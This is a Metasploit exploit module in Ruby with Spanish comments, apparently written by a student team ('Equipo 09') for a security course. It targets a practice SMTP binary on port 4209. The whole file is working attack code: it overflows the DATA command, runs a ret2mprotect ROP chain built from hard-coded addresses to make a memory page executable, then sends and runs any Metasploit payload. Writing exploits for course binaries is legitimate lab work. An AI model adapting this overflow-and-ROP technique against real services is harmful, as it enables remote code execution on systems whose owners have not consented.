class MetasploitModule < Msf::Exploit::Remote
  Rank = GreatRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'        => 'SMTP Buffer Overflow ret2mprotect (SSI Equipo 09)',
      'Description' => %q{
        Desbordamiento de buffer en la entrada DATA del servicio SMTP
        del binario de practicas (ELF 32-bit estatico, NX activo).
        Usa una cadena ROP ret2mprotect para hacer ejecutable una pagina
        del BSS, leer en ella el payload con read() y saltar a el,
        permitiendo la ejecucion de cualquier payload de Metasploit.
      },
      'Author'      => ['Equipo 09'],
      'License'     => MSF_LICENSE,
      'Platform'    => 'linux',
      'Arch'        => ARCH_X86,
      'Payload'     => {
        'Space'    => 0x400,
        'BadChars' => ""
      },
      'Targets'     => [
        [ 'Linux x86 - smtp1.32.bin (Equipo 09)',
          {
            'Offset'   => 396,
            'Mprotect' => 0x0807eca0,
            'Read'     => 0x0807d730,
            'Pop3Ret'  => 0x0807fbfc,
            'BssPage'  => 0x08110000,
            'BssSc'    => 0x08110800,
            'PageLen'  => 0x1000,
            'Prot'     => 7,
            'ScLen'    => 0x400
          }
        ]
      ],
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-01-01'
    ))

    register_options([ Opt::RPORT(4209) ])
  end

  def build_rop
    t = target
    rop  = ''
    rop << [t['Mprotect']].pack('V')
    rop << [t['Pop3Ret']].pack('V')
    rop << [t['BssPage']].pack('V')
    rop << [t['PageLen']].pack('V')
    rop << [t['Prot']].pack('V')
    rop << [t['Read']].pack('V')
    rop << [t['Pop3Ret']].pack('V')
    rop << [0].pack('V')
    rop << [t['BssSc']].pack('V')
    rop << [t['ScLen']].pack('V')
    rop << [t['BssSc']].pack('V')
    rop
  end

  def read_reply(tout = 3)
    sock.get_once(-1, tout)
  rescue ::EOFError, ::Rex::ConnectionError
    nil
  end

  def exploit
    rop = build_rop
    if rop.include?("\x0a")
      fail_with(Failure::BadConfig, 'La cadena ROP contiene 0x0a (salto de linea)')
    end

    connect
    read_reply

    sock.put("MAIL FROM: a\n"); read_reply
    sock.put("RCPT TO: b\n"); read_reply
    sock.put("DATA\n"); read_reply

    buf  = rand_text_alpha(target['Offset'])
    buf << rop
    print_status("Enviando overflow + cadena ROP (#{buf.length} bytes)...")
    sock.put(buf + "\n")

    sock.put(".\n")
    Rex.sleep(0.5)

    print_status("Enviando payload (#{payload.encoded.length} bytes)...")
    sock.put(payload.encoded)
    handler
    Rex.sleep(3)
  end
end
